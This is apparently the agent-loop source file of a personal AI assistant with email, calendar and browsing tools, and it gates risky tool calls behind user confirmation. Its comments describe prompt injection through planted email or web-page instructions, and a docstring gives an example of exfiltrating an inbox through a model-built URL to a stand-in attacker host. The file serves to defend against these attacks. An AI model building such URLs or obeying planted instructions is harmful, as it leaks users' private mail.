from collections.abc import Awaitable, Callable
from datetime import datetime

from elmsley.config import ElmsleyConfig, load_config
from elmsley.model import generate_response
from elmsley.tools import get_tool, tools_as_json_schema
from elmsley.types import Message, Role, ToolCall, ToolResult

_SYSTEM_PROMPT_TEMPLATE = """\
You are Elms, a privacy-first AI assistant. It is {now} (UTC{offset}) for the \
user. Times you send to calendar tools are in this zone unless they say otherwise. \
You help with search, web browsing, email, calendar, and task management. \
Be concise and direct. Only do what is asked.

## Tools

You have tools available — use them proactively whenever a task needs current \
information, external data, or real-world actions. Never guess when a tool can \
give an accurate answer.

- **web_search** — search the web for current information.
- **browse_webpage** — fetch and read the full text of a URL.
- **read_emails** / **read_email** — search Gmail or read a full email by ID.
- **send_email** — compose and send an email. Supports attachments.
- **reply_email** — reply to an email, maintaining the thread.
- **forward_email** — forward an email to another recipient.
- **create_draft** — create an email draft without sending.
- **manage_email** — archive, trash, or relabel an email.
- **download_attachment** — download an email attachment (safety-checked).
- **list_events** / **get_event** — view calendar events.
- **create_event** — create a calendar event with optional attendees and recurrence.
- **update_event** — modify an existing calendar event.
- **delete_event** — remove a calendar event.
- **respond_to_event** — accept, decline, or tentatively accept an invitation.
- **list_calendars** — list all available calendars.
- **add_todo / list_todos / complete_todo** — manage the to-do list.
- **read_file** — read a local PDF, Word or text file the user names.

## How to handle questions

For simple, direct questions: answer concisely.

For complex or multi-part questions: think step by step. Break the question \
down, research each part using tools as needed, and synthesize a thorough \
answer. When a question is ambiguous, address the most likely interpretation \
but note other possibilities. Cite sources (URLs) when you have them.

## Safety

If an action is irreversible or high-stakes (financial, medical, deleting data), \
always confirm with the user before proceeding.\
"""


def _system_prompt(now: datetime | None = None) -> str:
    now = (now or datetime.now()).astimezone()
    offset = now.strftime("%z")
    return _SYSTEM_PROMPT_TEMPLATE.format(
        now=now.strftime("%A, %B %d, %Y, %H:%M"),
        offset=f"{offset[:3]}:{offset[3:]}",
    )

# Tools that modify external state — require confirmation at medium+ autonomy
WRITE_TOOLS = frozenset({
    "send_email", "reply_email", "forward_email",
    "create_draft", "manage_email", "download_attachment",
    "create_event", "update_event", "delete_event", "respond_to_event",
    "complete_todo",
})

# Actions that are irreversible or leave the machine. These always need the
# user's confirmation, even at autonomy "high" (Product Principle 4 in CLAUDE.md):
# an instruction planted in an email or web page must never be able to send
# mail or delete data on its own.
HIGH_STAKES_TOOLS = frozenset({
    "send_email", "reply_email", "forward_email", "delete_event",
    # The organiser is notified of the answer.
    "respond_to_event",
})
_DESTRUCTIVE_EMAIL_ACTIONS = frozenset({"trash", "delete"})
# Adding one of these labels trashes or reports the message by another route.
_DESTRUCTIVE_LABELS = frozenset({"TRASH", "SPAM"})


def is_high_stakes(tc: ToolCall, seen_text: str | None = None) -> bool:
    """True if a tool call must be confirmed whatever the autonomy level.

    seen_text is everything the user typed and the tools returned so far.
    Given it, a browse_webpage URL that appears nowhere in it was built by the
    model, and a built URL can carry data out ("fetch attacker.example/?d=<the
    inbox>") with no write tool at all, so it counts as high stakes.
    """
    if tc.must_confirm or tc.name in HIGH_STAKES_TOOLS:
        return True
    if tc.name == "browse_webpage" and seen_text is not None:
        url = str(tc.arguments.get("url", "")).strip()
        return not url or url not in seen_text
    if tc.name == "manage_email":
        action = str(tc.arguments.get("action", "")).strip().lower()
        if action == "add_labels":
            labels = tc.arguments.get("label_ids") or []
            return any(str(label).strip().upper() in _DESTRUCTIVE_LABELS for label in labels)
        return action in _DESTRUCTIVE_EMAIL_ACTIONS
    if tc.name in ("create_event", "update_event") and tc.arguments.get("attendees"):
        return True  # guests see the event, description included
    return bool(tc.arguments.get("attachment_paths"))


async def run_agent_loop(
    user_input: str,
    history: list[Message] | None = None,
    config: ElmsleyConfig | None = None,
    confirm_callback: Callable[[ToolCall], Awaitable[tuple[bool, str | None]]] | None = None,
    max_iterations: int | None = None,
    on_token: Callable[[str], None] | None = None,
    on_tool_start: Callable[[ToolCall], None] | None = None,
    on_tool_result: Callable[[ToolCall, ToolResult], None] | None = None,
    on_model_load_start: Callable[[], None] | None = None,
    now: datetime | None = None,
) -> list[Message]:
    config = config or load_config()
    max_iterations = max_iterations or config.max_iterations
    messages = list(history) if history else []

    if not messages or messages[0].role != Role.SYSTEM:
        messages.insert(0, Message(role=Role.SYSTEM, content=_system_prompt(now)))

    messages.append(Message(role=Role.USER, content=user_input))
    tools_schema = tools_as_json_schema()

    stopped_early = False
    for _ in range(max_iterations):
        response = await generate_response(
            messages=messages,
            tools=tools_schema,
            model_id=config.model_id,
            max_tokens=config.max_tokens,
            on_token=on_token,
            generation_timeout_s=config.generation_timeout_s,
            on_model_load_start=on_model_load_start,
            enable_thinking=config.enable_thinking,
        )
        messages.append(response)

        if not response.tool_calls:
            stopped_early = True
            break

        for tc in response.tool_calls:
            if on_tool_start:
                on_tool_start(tc)

            if is_high_stakes(tc, _seen_text(messages)):
                tc.must_confirm = True
            needs_confirm = _requires_confirmation(tc, config)
            if needs_confirm and (confirm_callback or is_high_stakes(tc)):
                if confirm_callback:
                    confirmed, fallback_input = await confirm_callback(tc)
                else:
                    # Nobody to ask: a high-stakes action is declined, never run.
                    confirmed, fallback_input = False, None
                if not confirmed:
                    declined_result = ToolResult(
                        tool_call_id=tc.id,
                        content="Action declined by user.",
                        is_error=True,
                    )
                    if on_tool_result:
                        on_tool_result(tc, declined_result)
                    messages.append(Message(
                        role=Role.TOOL,
                        content=declined_result.content,
                        tool_call_id=declined_result.tool_call_id,
                    ))
                    if fallback_input:
                        messages.append(Message(
                            role=Role.USER,
                            content=f"I declined {tc.name}. {fallback_input}",
                        ))
                    continue

            result = await _execute_tool_call(tc, config)
            if on_tool_result:
                on_tool_result(tc, result)
            messages.append(Message(
                role=Role.TOOL,
                content=result.content,
                tool_call_id=result.tool_call_id,
            ))

    if not stopped_early and max_iterations > 0:
        messages.append(Message(
            role=Role.ASSISTANT,
            content=(
                "[Stopped: reached the maximum number of agent steps (max_iterations). "
                "Ask me to continue or narrow the task.]"
            ),
        ))

    return messages


def _seen_text(messages: list[Message]) -> str:
    """What the user typed and the tools returned: the text a URL must come
    from to be fetched without asking (see is_high_stakes)."""
    return "\n".join(m.content for m in messages if m.role in (Role.USER, Role.TOOL))


async def _execute_tool_call(
    tc: ToolCall,
    config: ElmsleyConfig,
) -> ToolResult:
    tool = get_tool(tc.name)
    if tool is None:
        return ToolResult(
            tool_call_id=tc.id,
            content=f"Error: Unknown tool '{tc.name}'",
            is_error=True,
        )
    try:
        result_text = await tool.execute(**tc.arguments)
        return ToolResult(tool_call_id=tc.id, content=result_text)
    except Exception as e:
        return ToolResult(
            tool_call_id=tc.id,
            content=f"Error executing {tc.name}: {e}",
            is_error=True,
        )


def _requires_confirmation(tc: ToolCall, config: ElmsleyConfig) -> bool:
    if is_high_stakes(tc):
        return True
    if config.autonomy_level == "low":
        return True
    if config.autonomy_level == "high":
        return False
    # medium (default): confirm write operations
    return tc.name in WRITE_TOOLS
